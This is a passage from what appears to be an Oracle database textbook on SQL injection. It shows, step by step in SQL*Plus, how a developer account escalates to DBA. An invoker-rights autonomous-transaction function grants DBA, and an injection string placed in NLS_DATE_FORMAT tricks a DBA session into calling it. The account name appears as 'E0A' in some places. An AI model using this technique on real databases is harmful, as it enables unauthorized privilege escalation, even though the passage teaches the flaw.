the account exploiting this bug has CREATE PROCEDURE, that stored procedure allows him to execute any command that EODA could execute! To see this, we’ll grant CREATE PROCEDURE to the schema, as follows:

```
DEVACCT@ORA12CRI> connect eoda/foo
Connected.
EODA@ORA12CRI> grant create procedure to devacct;
Grant succeeded.
EODA@ORA12CRI> connect devacct/foobar;
Connected.
```

> Note This example assumes that the user E0A has been granted the DBA role with the ADMIN OPTION.

And then as the developer, we’ll create a function that grants DBA. There are two important facts about this function: it is an invoker rights routine, meaning that it will execute with the privileges granted to the person executing the routine, and it is a pragma autonomous_transaction routine, meaning that it creates a subtransaction that will commit or rollback before the routine returns, therefore making it eligible to be called from SQL. Here is that function:

```
DEVACCT@ORA12CRI> create or replace function foo
  2 return varchar2
  3 authid CURRENT_USER
  4 as
  5 pragma autonomous_transaction;
  6 begin
  7 execute immediate 'grant dba to devacct';
  8 return null;
  9 end;
  10 /
```

Function created.

Now all we have to do is “trick” E0A (a DBA that can grant DBA to others) into running this function. Given what we’ve done to exploit the SQL injection flaw, this is easy. We’ll set our NLS_DATE_FORMAT to include a reference to this function and grant execute on it to EODA:

```
DEVACCT@ORA12CRI> alter session set
  2 nls_date_format = '''''union select devacct.foo from dual--'';
Session altered.
```

```
DEVACCT@ORA12CRI> grant execute on foo to eoda;
Grant succeeded.
```